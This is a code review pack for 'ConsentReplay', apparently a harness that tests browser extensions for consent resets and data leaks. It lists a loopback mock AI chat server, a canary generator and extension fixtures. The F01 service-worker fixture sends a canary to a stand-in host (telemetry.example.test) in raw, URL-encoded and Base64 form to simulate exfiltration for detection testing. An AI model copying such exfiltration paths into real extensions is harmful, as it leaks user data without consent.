# REVIEW_PACK_06 — mock page / canary

P015 ConsentReplay · T012 独立安全与代码审查（R1）。生成：`node 06_review/scripts/build-review-packs.cjs`。
本包文件数：43。每个文件均带 SHA-256（生成时按实际字节计算）与行号源码原文。

## 审查结论（本包）

- Mock 页与 canary 生成干净：仅 loopback 绑定、canary HTML 转义、no-store、请求日志、无外部资源；canary 128-bit crypto.randomBytes，每实例去重登记。
- Fixture SW 是 observer 机制的证据：全部 16 个 sw.js 除头部注释与 BEHAVIOR 常量外完全相同（已 diff 验证）；content.js 全部相同（仅 fixture ID 注释不同）。
- FIXTURE_MATRIX 明确写了 E8 的设计意图（记录 V2 阶段本地请求，否则 F01 误判 NO_EGRESS_OBSERVED）与 observer 说明（fixtures 未被 observer 插桩；事件来自 fixture 自身 SW 的事件日志）——F-01/F-14 的设计背景证据。

## 文件清单

| 文件 | SHA-256 | 行数 | 字节 | 阅读状态 | 结论 |
|---|---|---|---|---|---|
| `02_orchestrator/src/mock-page/mock-ai-page-server.cjs` | `320f3376ff9727d0adabe9e85e4d2de7fcc984b1ab486a9ec90110dabae76077` | 160 | 5911 | full | finding（F-19 (URL 边界)） |
| `02_orchestrator/src/mock-page/canary-generator.cjs` | `9151c261188ba4d423e9378c9a7d69fbc7c0926c9a167c6a2133bad4fc3329a1` | 125 | 3998 | full | clean |
| `02_orchestrator/src/mock-page/mock-ai-page.html` | `b51028f1ce6a2d37e99b4cbc76f1dcb5c7d6077162c5a50c74576e59f9470f47` | 67 | 2809 | full | clean |
| `04_fixtures/F01/v1/sw.js` | `c924c14f45298ec017008620b6396cf6ae279b628e90fa7fb232d45c746a1bcd` | 108 | 4304 | full | finding（F-14 (证据：observer 代码位于被测扩展内)） |
| `04_fixtures/F01/v2/sw.js` | `cb4dfc835376bc9cbdbb991db526ffd02e17f130b104dee8d2b2382191b0c818` | 108 | 4314 | full | finding（F-14 (证据)） |
| `04_fixtures/F01/v2/content.js` | `c692709331cc9d28371c7b313666349b70ee4222e3fd49cb6651185accb54258` | 12 | 425 | full | clean |
| `04_fixtures/FIXTURE_MATRIX.md` | `05eea895c286e8328dc743e9b67eab47e43f6f332280eda36df4da302df9e1b5` | 52 | 3517 | full | finding（F-01/F-14 (设计意图证据)） |
| `04_fixtures/F01/expected.json` | `010b76c3ec34e27d0cb099645bda33cd089179d5725bdb1a37c7b95bcef883b4` | 81 | 3715 | full | clean |
| `04_fixtures/F02/v1/sw.js` | `26ecd73d258d19dc108ebf684735ec4bca1da29b2cbf748e2b2b2b07c8c9e37d` | 108 | 4304 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F02/v1/content.js` | `b297cf543b7f13274059e054a3e3e43895aed2297f2e8ddd870fb238b62801e7` | 12 | 425 | full-template | clean |
| `04_fixtures/F02/v2/sw.js` | `86a27c5d5e8273189c423f21c113ab9efd7c207c51ac0633774543c3fd223a67` | 108 | 4316 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F02/v2/content.js` | `b297cf543b7f13274059e054a3e3e43895aed2297f2e8ddd870fb238b62801e7` | 12 | 425 | full-template | clean |
| `04_fixtures/F02/expected.json` | `aac00a835d95a994230c0b3a7e11dad8703b0dce882d153baa100ae92b564c6e` | 80 | 3349 | not-read | not-read（未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读） |
| `04_fixtures/F03/v1/sw.js` | `7fe8b8824946aa1386873c79831ff01aeb3ac05bacc68b5f74fa161154d6657e` | 108 | 4304 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F03/v1/content.js` | `7cdbe3025d54a44569309b67967ba61c58e2fe376f077093aaee8f4be063e787` | 12 | 425 | full-template | clean |
| `04_fixtures/F03/v2/sw.js` | `ce2558a9002cf285f69dfaf3bb26444d5c6725b2745866be85383163292e5328` | 108 | 4312 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F03/v2/content.js` | `7cdbe3025d54a44569309b67967ba61c58e2fe376f077093aaee8f4be063e787` | 12 | 425 | full-template | clean |
| `04_fixtures/F03/expected.json` | `30a761f006d42ffe61a7d1df2feff5dcdc583a9e905c8520374ee423de4989e8` | 93 | 3850 | not-read | not-read（未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读） |
| `04_fixtures/F04/v1/sw.js` | `3f985508657d0ccd8f385b746664fff09afdd4127467556e2d4bec12b81e3dfe` | 108 | 4304 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F04/v1/content.js` | `74415fbce84d3c33a7f28277fdce0c16f7b1be9f0777b65e9fa424b400901662` | 12 | 425 | full-template | clean |
| `04_fixtures/F04/v2/sw.js` | `8a3e4bcb9255f589e424403715036bc73d1b8a2043d4554d11ee446ba647452d` | 108 | 4312 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F04/v2/content.js` | `74415fbce84d3c33a7f28277fdce0c16f7b1be9f0777b65e9fa424b400901662` | 12 | 425 | full-template | clean |
| `04_fixtures/F04/expected.json` | `6def13b6baa015730e0885d40f5a5210b41dbb2b9ce581169141d3337006a438` | 93 | 3850 | not-read | not-read（未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读） |
| `04_fixtures/F05/v1/sw.js` | `a8eb5464f61222956730c55e26325e6cfcabce83a7ffc6b1647050c351ed0047` | 108 | 4304 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F05/v1/content.js` | `c56d9e27660457706f0fa65d47ae6d2f4fff5e9662e5ef03863eb5f6bc9264c2` | 12 | 425 | full-template | clean |
| `04_fixtures/F05/v2/sw.js` | `ab7434e6c5eb38db45abcc9b487bb5603d15d73f61d8934bea980df5996455c0` | 108 | 4318 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F05/v2/content.js` | `c56d9e27660457706f0fa65d47ae6d2f4fff5e9662e5ef03863eb5f6bc9264c2` | 12 | 425 | full-template | clean |
| `04_fixtures/F05/expected.json` | `e1efc7e7f4909fda8dcefb97792181c97427035ba04728b181b5fdcc9cb3646e` | 93 | 3856 | not-read | not-read（未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读） |
| `04_fixtures/F06/v1/sw.js` | `6192c7536a2b22224a575ac183adb9762e503f14d6c0de1f707a7bb8b47fd3df` | 108 | 4304 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F06/v1/content.js` | `850bd9da0324266fed127a553c20f261166d4bf4b12a9c58c473b847bfbe6613` | 12 | 425 | full-template | clean |
| `04_fixtures/F06/v2/sw.js` | `26b227e04b372a649b5a7a5f717f849afd08e3fa1e5103b3409efaabaef698ce` | 108 | 4314 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F06/v2/content.js` | `850bd9da0324266fed127a553c20f261166d4bf4b12a9c58c473b847bfbe6613` | 12 | 425 | full-template | clean |
| `04_fixtures/F06/expected.json` | `b45702d1529dbd2f544567ef0dfe8cfd7aedc7d4033e9266e7a6a9d349387c6d` | 93 | 3926 | not-read | not-read（未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读） |
| `04_fixtures/F07/v1/sw.js` | `81fd203339fdf993594dbbe277c54078c287435efb6140c5384daec447b5df8c` | 108 | 4304 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F07/v1/content.js` | `16304d0f6813bb18514cc9f2ed820d9073464991afc72fb8b5dc8091e077c190` | 12 | 425 | full-template | clean |
| `04_fixtures/F07/v2/sw.js` | `c878ffa446acb043e4f57b0a18d4f9a7872ee59034ce3b5619cc6d52c1e70f93` | 108 | 4316 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F07/v2/content.js` | `16304d0f6813bb18514cc9f2ed820d9073464991afc72fb8b5dc8091e077c190` | 12 | 425 | full-template | clean |
| `04_fixtures/F07/expected.json` | `3894ff800072f46945a65ed94be630fc51e653702cb3b79c641e8cc65342dc5f` | 81 | 3500 | not-read | not-read（未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读） |
| `04_fixtures/F08/v1/sw.js` | `2f1250bf9cb4f8f0b52a299cd3dda7ec32bcfd0aa36d0e25564c82427faaffe7` | 108 | 4304 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F08/v1/content.js` | `0da15d772e0f6e04f5871e421f302ac6ffce3bc46ef2991d5fd9596ca3a9534e` | 12 | 425 | full-template | clean |
| `04_fixtures/F08/v2/sw.js` | `b304a6eeeeb3e02b4a90cdb966afd9b65829d8a51938cafc412f6b93e3cb3815` | 108 | 4304 | full-template | finding（F-14 (证据：同 F01)） |
| `04_fixtures/F08/v2/content.js` | `0da15d772e0f6e04f5871e421f302ac6ffce3bc46ef2991d5fd9596ca3a9534e` | 12 | 425 | full-template | clean |
| `04_fixtures/F08/expected.json` | `f7a29a26b91b66d0233dd58ba7a6d36b7773c826514c207f16a9651cd9e5198e` | 72 | 3097 | not-read | not-read（未逐个全文阅读：以 test:golden/test:oracle 运行证据为准；F01 已全文阅读） |

## 02_orchestrator/src/mock-page/mock-ai-page-server.cjs

- SHA-256：`320f3376ff9727d0adabe9e85e4d2de7fcc984b1ab486a9ec90110dabae76077`
- 用途：产品 mock AI 页服务器（仅 127.0.0.1，canary HTML 转义）
- 对应需求：THREAT_MODEL T-08 / T008
- 相关测试/证据：test:unit (mock)
- 阅读状态：full；结论：finding；关联：F-19 (URL 边界)

```javascript
   1| 'use strict';
   2| /**
   3|  * P015-T008 MockAIPageServer — product version of the S0 mock AI page.
   4|  *
   5|  * What it replaces: the S0 harness served `/mock-ai.html` from the
   6|  * frozen `s0/server.cjs` control server (:8901), with the run canary
   7|  * embedded. That server is frozen evidence and must not be modified;
   8|  * this module is the product server the runner will use instead
   9|  * (integration point documented in README.md; the T005 runner still
  10|  * reuses the S0 route until a later task wires this one in — this task
  11|  * does not modify the runner).
  12|  *
  13|  * Contract (frozen, T002):
  14|  *  - PROJECT_BOOK §9.4 / §11: one local synthetic AI chat DOM, one
  15|  *    unique canary per run, no login to any real AI service.
  16|  *  - THREAT_MODEL.md T-08: mockPagePath must be a local address
  17|  *    (schema regex); this server binds 127.0.0.1 ONLY and refuses any
  18|  *    non-loopback host in the constructor.
  19|  *  - ADR-001 D-3: one local mock page + one canary group + one local
  20|  *    sink; canary used once and discarded.
  21|  *
  22|  * Behaviour:
  23|  *  - GET  /mock-ai.html — the synthetic chat page (template
  24|  *    mock-ai-page.html) with the current canary injected. Served with
  25|  *    `Cache-Control: no-store` so a rotated canary can never be served
  26|  *    stale from cache.
  27|  *  - GET  /health — `{"ok":true}` liveness probe.
  28|  *  - Any other path — 404 `not found`.
  29|  *  - Every request is appended to `requestLog` ({ at, method, path })
  30|  *    — the evidence the runner uses to prove the mock page actually
  31|  *    loaded (local GET /mock-ai.html >= 1).
  32|  *  - `setCanary(canary)` validates against the frozen schema pattern
  33|  *    and rotates the served canary; the previously served canary is
  34|  *    never served again by this instance.
  35|  *  - The rendered page contains NO external resources (unit-tested).
  36|  *
  37|  * No external network, no disk writes (template is read once at
  38|  * construction), no model calls. Node built-ins only.
  39|  */
  40| const fs = require('node:fs');
  41| const http = require('node:http');
  42| const path = require('node:path');
  43| 
  44| const { validateCanary } = require('./canary-generator.cjs');
  45| 
  46| const TEMPLATE_PATH = path.join(__dirname, 'mock-ai-page.html');
  47| const CANARY_PLACEHOLDER = '{{CANARY}}';
  48| 
  49| function escapeHtml(s) {
  50|   return String(s)
  51|     .replace(/&/g, '&amp;')
  52|     .replace(/</g, '&lt;')
  53|     .replace(/>/g, '&gt;')
  54|     .replace(/"/g, '&quot;')
  55|     .replace(/'/g, '&#39;');
  56| }
  57| 
  58| class MockAIPageServer {
  59|   /**
  60|    * @param {object} [opts]
  61|    * @param {string} [opts.host='127.0.0.1'] — loopback only; anything
  62|    *   else throws (T-08: the mock page must be a local address).
  63|    * @param {number} [opts.port=0] — 0 = ephemeral port (recommended:
  64|    *   parallel-safe, no fixed-port collisions with the T005 runner).
  65|    * @param {string} [opts.canary=''] — initial canary ('' = page served
  66|    *   with an empty canary slot until setCanary is called).
  67|    */
  68|   constructor(opts) {
  69|     const o = opts || {};
  70|     this.host = o.host || '127.0.0.1';
  71|     if (this.host !== '127.0.0.1' && this.host !== 'localhost' && this.host !== '::1') {
  72|       throw new Error(
  73|         `MockAIPageServer refuses non-loopback host ${JSON.stringify(this.host)} ` +
  74|           `(mock page must be a local address, THREAT_MODEL.md T-08)`
  75|       );
  76|     }
  77|     this.port = o.port === undefined || o.port === null ? 0 : o.port;
  78|     this.template = fs.readFileSync(TEMPLATE_PATH, 'utf8');
  79|     if (!this.template.includes(CANARY_PLACEHOLDER)) {
  80|       throw new Error(`mock page template ${TEMPLATE_PATH} is missing the ${CANARY_PLACEHOLDER} placeholder`);
  81|     }
  82|     this.canary = '';
  83|     if (o.canary !== undefined && o.canary !== null && o.canary !== '') {
  84|       this.setCanary(o.canary);
  85|     }
  86|     this.requestLog = [];
  87|     this.server = null;
  88|     this.addressInfo = null;
  89|   }
  90| 
  91|   /** Rotate the served canary (validated; the old value is never served again). */
  92|   setCanary(canary) {
  93|     validateCanary(canary, 'canary');
  94|     this.canary = canary;
  95|     return this.canary;
  96|   }
  97| 
  98|   get url() {
  99|     if (!this.addressInfo) return null;
 100|     return `http://${this.addressInfo.address}:${this.addressInfo.port}/mock-ai.html`;
 101|   }
 102| 
 103|   get healthUrl() {
 104|     if (!this.addressInfo) return null;
 105|     return `http://${this.addressInfo.address}:${this.addressInfo.port}/health`;
 106|   }
 107| 
 108|   renderPage() {
 109|     const safe = escapeHtml(this.canary);
 110|     return this.template.split(CANARY_PLACEHOLDER).join(safe);
 111|   }
 112| 
 113|   listen() {
 114|     if (this.server) return Promise.resolve(this.addressInfo);
 115|     return new Promise((resolve, reject) => {
 116|       const server = http.createServer((req, res) => {
 117|         let pathname = '/';
 118|         try {
 119|           pathname = new URL(req.url || '/', 'http://127.0.0.1').pathname;
 120|         } catch (_) {
 121|           pathname = '/';
 122|         }
 123|         this.requestLog.push({ at: new Date().toISOString(), method: req.method, path: pathname });
 124|         if (req.method === 'GET' && pathname === '/mock-ai.html') {
 125|           res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store' });
 126|           res.end(this.renderPage());
 127|         } else if (req.method === 'GET' && pathname === '/health') {
 128|           res.writeHead(200, { 'Content-Type': 'application/json' });
 129|           res.end('{"ok":true}');
 130|         } else {
 131|           res.writeHead(404, { 'Content-Type': 'text/plain' });
 132|           res.end('not found');
 133|         }
 134|       });
 135|       server.on('error', reject);
 136|       server.listen(this.port, this.host, () => {
 137|         this.server = server;
 138|         this.addressInfo = server.address();
 139|         resolve(this.addressInfo);
 140|       });
 141|     });
 142|   }
 143| 
 144|   close() {
 145|     if (!this.server) return Promise.resolve();
 146|     const server = this.server;
 147|     this.server = null;
 148|     this.addressInfo = null;
 149|     return new Promise((resolve) => {
 150|       try {
 151|         server.close(() => resolve());
 152|       } catch (_) {
 153|         resolve();
 154|       }
 155|     });
 156|   }
 157| }
 158| 
 159| module.exports = { MockAIPageServer, escapeHtml, CANARY_PLACEHOLDER };
```

## 02_orchestrator/src/mock-page/canary-generator.cjs

- SHA-256：`9151c261188ba4d423e9378c9a7d69fbc7c0926c9a167c6a2133bad4fc3329a1`
- 用途：每 run 唯一 canary（128-bit，CRP_CANARY_<16hex>+<16hex>）
- 对应需求：PROJECT_BOOK §9.4 / T008
- 相关测试/证据：test:unit (mock)
- 阅读状态：full；结论：clean

```javascript
   1| 'use strict';
   2| /**
   3|  * P015-T008 CanaryGenerator — one unique synthetic canary per run.
   4|  *
   5|  * Contract (frozen, T002):
   6|  *  - PROJECT_BOOK §9.4: each run uses one unpredictable synthetic
   7|  *    string, e.g. `CRP_CANARY_<random>`; one canary group per run, never
   8|  *    reused.
   9|  *  - replay-scenario.schema.json: canaryText MUST match
  10|  *    `^CRP_CANARY_[A-Za-z0-9+/_-]+$` (random segment: letters, digits,
  11|  *    `+`, `/`, `_`, `-` only, so URL / Base64 detection can restore it
  12|  *    unambiguously).
  13|  *  - ADR-001 D-3: one local mock page + one canary group + one local
  14|  *    sink; canary is used once and discarded, never reused.
  15|  *  - THREAT_MODEL.md T-02/T-07: the sink checks raw / URL / Base64 /
  16|  *    JSON-escaped encodings; this module provides the three encodings
  17|  *    the positive control needs (raw, URL, Base64). It does NOT claim
  18|  *    to cover every possible encoding — that limitation is frozen.
  19|  *
  20|  * Shape: `CRP_CANARY_<16 hex>+<16 hex>` — the same shape the T005
  21|  * runner's `randomCanary('CRP_CANARY')` produces (128 bits of entropy
  22|  * from node:crypto), so existing sink detection (S0 server, T003 live
  23|  * checks, T005 positive control) matches it without changes.
  24|  *
  25|  * Uniqueness guarantee: each CanaryGenerator instance keeps a registry
  26|  * of every canary it has issued in this process and refuses to issue
  27|  * the same value twice (regenerates on the astronomically unlikely
  28|  * collision). Uniqueness ACROSS processes / runs is provided by the
  29|  * 128-bit randomness, not by the registry — the registry is a
  30|  * defence-in-depth record, and the issued list is part of the run
  31|  * evidence (see `issued()`).
  32|  *
  33|  * No network, no disk writes, no model calls. Pure node:crypto.
  34|  */
  35| const crypto = require('node:crypto');
  36| 
  37| const CANARY_PREFIX = 'CRP_CANARY';
  38| const CANARY_PATTERN = /^CRP_CANARY_[A-Za-z0-9+/_-]+$/;
  39| 
  40| class CanaryError extends Error {
  41|   constructor(message) {
  42|     super(message);
  43|     this.name = 'CanaryError';
  44|     this.code = 'CANARY_INVALID';
  45|   }
  46| }
  47| 
  48| function isValidCanary(value) {
  49|   return typeof value === 'string' && CANARY_PATTERN.test(value);
  50| }
  51| 
  52| function validateCanary(value, label) {
  53|   if (!isValidCanary(value)) {
  54|     throw new CanaryError(
  55|       `${label || 'canary'} is not a valid canary (expected CRP_CANARY_<random>, ` +
  56|         `random segment [A-Za-z0-9+/_-]+): ${JSON.stringify(value)}`
  57|     );
  58|   }
  59|   return value;
  60| }
  61| 
  62| function randomSegment() {
  63|   const hex = () => crypto.randomBytes(8).toString('hex');
  64|   return `${hex()}+${hex()}`;
  65| }
  66| 
  67| class CanaryGenerator {
  68|   constructor() {
  69|     this.issued = new Set();
  70|   }
  71| 
  72|   /**
  73|    * Generate one fresh canary. Never returns a value this instance has
  74|    * already issued. The returned value always matches CANARY_PATTERN.
  75|    */
  76|   generate() {
  77|     let canary;
  78|     do {
  79|       canary = `${CANARY_PREFIX}_${randomSegment()}`;
  80|     } while (this.issued.has(canary));
  81|     this.issued.add(canary);
  82|     return canary;
  83|   }
  84| 
  85|   /** All canaries this instance has issued, in order (run evidence). */
  86|   issuedList() {
  87|     return [...this.issued];
  88|   }
  89| 
  90|   /** True iff this instance issued this exact canary before. */
  91|   hasIssued(canary) {
  92|     return this.issued.has(canary);
  93|   }
  94| }
  95| 
  96| /**
  97|  * The three encodings the sink checks for a canary (PROJECT_BOOK §9.4
  98|  * and the T005 positive control: raw, URL-encoded, Base64). The
  99|  * `base64` form is the standard Base64 of the UTF-8 bytes, exactly as
 100|  * the S0 sink computes it (`Buffer.from(canary).toString('base64')`).
 101|  */
 102| function canaryEncodings(canary) {
 103|   validateCanary(canary, 'canary');
 104|   return {
 105|     raw: canary,
 106|     url: encodeURIComponent(canary),
 107|     base64: Buffer.from(canary, 'utf8').toString('base64'),
 108|   };
 109| }
 110| 
 111| /** Default process-wide generator (convenience; tests use fresh instances). */
 112| const defaultGenerator = new CanaryGenerator();
 113| 
 114| module.exports = {
 115|   CANARY_PREFIX,
 116|   CANARY_PATTERN,
 117|   CanaryError,
 118|   CanaryGenerator,
 119|   isValidCanary,
 120|   validateCanary,
 121|   canaryEncodings,
 122|   generateCanary: () => defaultGenerator.generate(),
 123|   defaultGenerator,
 124| };
```

## 02_orchestrator/src/mock-page/mock-ai-page.html

- SHA-256：`b51028f1ce6a2d37e99b4cbc76f1dcb5c7d6077162c5a50c74576e59f9470f47`
- 用途：合成 AI 对话页模板（无外部资源，#send-button 触发）
- 对应需求：PROJECT_BOOK §9.4 / T008
- 相关测试/证据：test:unit (mock)
- 阅读状态：full；结论：clean

```html
   1| <!doctype html>
   2| <html lang="en">
   3| <head>
   4| <meta charset="utf-8">
   5| <title>Mock AI Chat (synthetic)</title>
   6| <!--
   7|   P015-T008 product mock AI chat page (template).
   8|   - Served ONLY by MockAIPageServer on 127.0.0.1; never fetched from any
   9|     real AI service. No external resources of any kind: no scripts,
  10|     stylesheets, fonts, images or links pointing outside this document
  11|     (unit-tested: the rendered page must contain no absolute URL, no
  12|     protocol-relative URL, no src attribute and no external href).
  13|   - {{CANARY}} is replaced (after validation + HTML-escaping) with the
  14|     run's single canary by MockAIPageServer. The canary appears in the
  15|     visible chat text AND in the dedicated #canary element (S0 parity:
  16|     the S0 mock-ai.html put the canary in <div id="canary">, and the
  17|     T003 fixture content scripts read page text).
  18|   - The single supported trigger is #send-button (MVP fallback:
  19|     fixed local page + single trigger selector). Clicking it appends a
  20|     new user message containing the canary and increments
  21|     #trigger-count, simulating a real chat send. The appended message
  22|     reads the canary from the #canary element at click time, so the
  23|     template itself never contains a canary value.
  24| -->
  25| <style>
  26|   body { font-family: sans-serif; margin: 2em; }
  27|   #banner { background: #fff3cd; border: 1px solid #cc0; padding: 0.5em; }
  28|   #chat { border: 1px solid #999; padding: 1em; margin: 1em 0; }
  29|   .msg { margin: 0.5em 0; }
  30|   .msg.user { color: #0645ad; }
  31|   .msg.ai { color: #222; }
  32|   #canary { font-family: monospace; background: #eee; padding: 0.25em; }
  33| </style>
  34| </head>
  35| <body>
  36| <div id="banner">Synthetic AI chat — mock page. No real AI service, no real account, no real conversation.</div>
  37| <h1>Synthetic AI chat</h1>
  38| <div id="chat">
  39|   <p class="msg user">Hello, synthetic user message.</p>
  40|   <p class="msg ai">Synthetic assistant reply. No real AI service involved.</p>
  41|   <p class="msg user">Please summarise this synthetic conversation: {{CANARY}}</p>
  42| </div>
  43| <div id="canary">{{CANARY}}</div>
  44| <div id="composer">
  45|   <input id="chat-input" type="text" value="Hello, synthetic user message." aria-label="Synthetic chat input">
  46|   <button id="send-button" type="button">Send</button>
  47|   <span>Triggers: <span id="trigger-count">0</span></span>
  48| </div>
  49| <script>
  50| (function () {
  51|   var count = 0;
  52|   var button = document.getElementById('send-button');
  53|   button.addEventListener('click', function () {
  54|     var canary = document.getElementById('canary').textContent;
  55|     var chat = document.getElementById('chat');
  56|     var p = document.createElement('p');
  57|     p.className = 'msg user sent';
  58|     p.textContent = 'Sent message: ' + canary;
  59|     chat.appendChild(p);
  60|     count += 1;
  61|     document.getElementById('trigger-count').textContent = String(count);
  62|   });
  63| })();
  64| </script>
  65| </body>
  66| </html>
```

## 04_fixtures/F01/v1/sw.js

- SHA-256：`c924c14f45298ec017008620b6396cf6ae279b628e90fa7fb232d45c746a1bcd`
- 用途：fixture F01 V1 service worker（observer 模板：onInstalled 上报 + onMessage）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full；结论：finding；关联：F-14 (证据：observer 代码位于被测扩展内)

```javascript
   1| 'use strict';
   2| // ConsentReplay fixture F01 V1 service worker.
   3| // Behaviour (frozen by T003, see 04_fixtures/F01/README.md):
   4| //   updateHandler=none, canaryAction=ignore
   5| const SINK = 'http://127.0.0.1:8901/event';
   6| const CONSENT_KEY = 'telemetryEnabled';
   7| const BEHAVIOR = {"updateHandler":"none","canaryAction":"ignore"};
   8| 
   9| async function postEvent(payload) {
  10|   try {
  11|     await fetch(SINK, {
  12|       method: 'POST',
  13|       headers: { 'Content-Type': 'application/json' },
  14|       body: JSON.stringify(payload),
  15|     });
  16|   } catch (_) {
  17|     // The sink is best-effort; storage.local is the authoritative record.
  18|   }
  19| }
  20| 
  21| chrome.runtime.onInstalled.addListener(async (details) => {
  22|   if (details.reason === 'update') {
  23|     if (BEHAVIOR.updateHandler === 'reset-true') {
  24|       await chrome.storage.local.set({ [CONSENT_KEY]: true });
  25|     } else if (BEHAVIOR.updateHandler === 'remove-key') {
  26|       await chrome.storage.local.remove(CONSENT_KEY);
  27|     }
  28|   }
  29|   const store = await chrome.storage.local.get([CONSENT_KEY, 'consentreplay_last_event']);
  30|   const event = {
  31|     kind: 'onInstalled',
  32|     reason: details.reason,
  33|     previousVersion: details.previousVersion || null,
  34|     version: chrome.runtime.getManifest().version,
  35|     consentValue: CONSENT_KEY in store ? store[CONSENT_KEY] : null,
  36|     at: new Date().toISOString(),
  37|   };
  38|   await chrome.storage.local.set({ consentReplayLastEvent: event });
  39|   await postEvent(event);
  40| });
  41| 
  42| chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  43|   (async () => {
  44|     try {
  45|       if (msg && msg.type === 'readConsent') {
  46|         const store = await chrome.storage.local.get([CONSENT_KEY]);
  47|         sendResponse({ consentValue: CONSENT_KEY in store ? store[CONSENT_KEY] : null });
  48|       } else if (msg && msg.type === 'writeConsent') {
  49|         await chrome.storage.local.set({ [CONSENT_KEY]: msg.value });
  50|         sendResponse({ ok: true });
  51|       } else if (msg && msg.type === 'requestUpdateCheck') {
  52|         chrome.runtime.requestUpdateCheck((status, details2) => {
  53|           sendResponse({ status, details: details2 || null });
  54|         });
  55|       } else if (msg && msg.type === 'canary') {
  56|         const result = await handleCanary(msg.value);
  57|         sendResponse(result);
  58|       } else {
  59|         sendResponse({ ok: false, error: 'unknown message type' });
  60|       }
  61|     } catch (e) {
  62|       sendResponse({ ok: false, error: String(e && e.message || e) });
  63|     }
  64|   })();
  65|   return true;
  66| });
  67| 
  68| async function handleCanary(canary) {
  69|   const at = new Date().toISOString();
  70|   if (BEHAVIOR.canaryAction === 'ignore') {
  71|     return { ok: true, action: 'ignored' };
  72|   }
  73|   if (BEHAVIOR.canaryAction === 'local-fetch') {
  74|     // F01: the worker touches only the local mock page; the canary is
  75|     // never placed in any request.
  76|     const r = await fetch('http://127.0.0.1:8901/mock-ai.html', { method: 'GET' });
  77|     await postEvent({ kind: 'activity', action: 'local-fetch', status: r.status, at });
  78|     return { ok: true, action: 'local-fetch', status: r.status };
  79|   }
  80|   const targets = [];
  81|   if (BEHAVIOR.canaryAction === 'egress-raw') {
  82|     targets.push({ encoding: 'raw', url: 'http://telemetry.example.test/collect?data=' + canary });
  83|   } else if (BEHAVIOR.canaryAction === 'egress-url') {
  84|     targets.push({ encoding: 'url', url: 'http://telemetry.example.test/collect?data=' + encodeURIComponent(canary) });
  85|   } else if (BEHAVIOR.canaryAction === 'egress-base64') {
  86|     targets.push({ encoding: 'base64', url: 'http://telemetry.example.test/collect?data=' + btoa(canary) });
  87|   } else if (BEHAVIOR.canaryAction === 'egress-ping') {
  88|     // F06: an external beacon with no canary in any encoding.
  89|     targets.push({ encoding: 'none', url: 'http://telemetry.example.test/ping' });
  90|   } else {
  91|     return { ok: false, error: 'unknown canaryAction ' + BEHAVIOR.canaryAction };
  92|   }
  93|   const results = [];
  94|   for (const t of targets) {
  95|     let status = null;
  96|     let error = null;
  97|     try {
  98|       const r = await fetch(t.url, { method: 'GET' });
  99|       status = r.status;
 100|     } catch (e) {
 101|       error = String(e && e.message || e);
 102|     }
 103|     results.push({ encoding: t.encoding, status, error, url: t.url });
 104|   }
 105|   await postEvent({ kind: 'egress', canary: BEHAVIOR.canaryAction === 'egress-ping' ? null : canary, results, at });
 106|   return { ok: true, action: 'egress', results };
 107| }
```

## 04_fixtures/F01/v2/sw.js

- SHA-256：`cb4dfc835376bc9cbdbb991db526ffd02e17f130b104dee8d2b2382191b0c818`
- 用途：fixture F01 V2 service worker（同上，canaryAction=local-fetch）
- 对应需求：T003
- 相关测试/证据：test:fixtures live 8/8
- 阅读状态：full；结论：finding；关联：F-14 (证据)

```javascript
   1| 'use strict';
   2| // ConsentReplay fixture F01 V2 service worker.
   3| // Behaviour (frozen by T003, see 04_fixtures/F01/README.md):
   4| //   updateHandler=none, canaryAction=local-fetch
   5| const SINK = 'http://127.0.0.1:8901/event';
   6| const CONSENT_KEY = 'telemetryEnabled';
   7| const BEHAVIOR = {"updateHandler":"none","canaryAction":"local-fetch"};
   8| 
   9| async function postEvent(payload) {
  10|   try {
  11|     await fetch(SINK, {
  12|       method: 'POST',
  13|       headers: { 'Content-Type': 'application/json' },
  14|       body: JSON.stringify(payload),
  15|     });
  16|   } catch (_) {
  17|     // The sink is best-effort; storage.local is the authoritative record.
  18|   }
  19| }
  20| 
  21| chrome.runtime.onInstalled.addListener(async (details) => {
  22|   if (details.reason === 'update') {
  23|     if (BEHAVIOR.updateHandler === 'reset-true') {
  24|       await chrome.storage.local.set({ [CONSENT_KEY]: true });
  25|     } else if (BEHAVIOR.updateHandler === 'remove-key') {
  26|       await chrome.storage.local.remove(CONSENT_KEY);
  27|     }
  28|   }
  29|   const store = await chrome.storage.local.get([CONSENT_KEY, 'consentreplay_last_event']);
  30|   const event = {
  31|     kind: 'onInstalled',
  32|     reason: details.reason,
  33|     previousVersion: details.previousVersion || null,
  34|     version: chrome.runtime.getManifest().version,
  35|     consentValue: CONSENT_KEY in store ? store[CONSENT_KEY] : null,
  36|     at: new Date().toISOString(),
  37|   };
  38|   await chrome.storage.local.set({ consentReplayLastEvent: event });
  39|   await postEvent(event);
  40| });
  41| 
  42| chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  43|   (async () => {
  44|     try {
  45|       if (msg && msg.type === 'readConsent') {
  46|         const store = await chrome.storage.local.get([CONSENT_KEY]);
  47|         sendResponse({ consentValue: CONSENT_KEY in store ? store[CONSENT_KEY] : null });
  48|       } else if (msg && msg.type === 'writeConsent') {
  49|         await chrome.storage.local.set({ [CONSENT_KEY]: msg.value });
  50|         sendResponse({ ok: true });
